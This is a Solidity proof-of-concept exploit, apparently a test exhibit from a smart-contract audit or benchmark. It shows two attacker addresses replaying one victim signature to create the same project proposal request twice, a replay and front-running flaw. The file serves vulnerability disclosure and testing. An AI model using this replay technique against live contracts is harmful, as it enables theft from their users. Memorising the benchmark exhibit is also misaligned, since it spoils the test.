// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_562_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        address e1 = address(0xE1);
        address e2 = address(0xE2);
        _attacker(e1);
        _attacker(e2);

        bytes32 pid = bytes32(uint256(0x1234));
        string memory rec = "rec";
        string memory url = "https://example.com";

        bytes32 digest = blueprint.getRequestProposalDigest(pid, rec, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(e1);
        bytes32 req1 = blueprint.createProjectIDAndProposalRequestWithSig(pid, rec, url, sig);
        assertTrue(req1 != bytes32(0), "e1 failed");

        vm.prank(e2);
        bytes32 req2 = blueprint.createProjectIDAndProposalRequestWithSig(pid, rec, url, sig);
        assertTrue(req2 != bytes32(0), "e2 failed");
    }
}
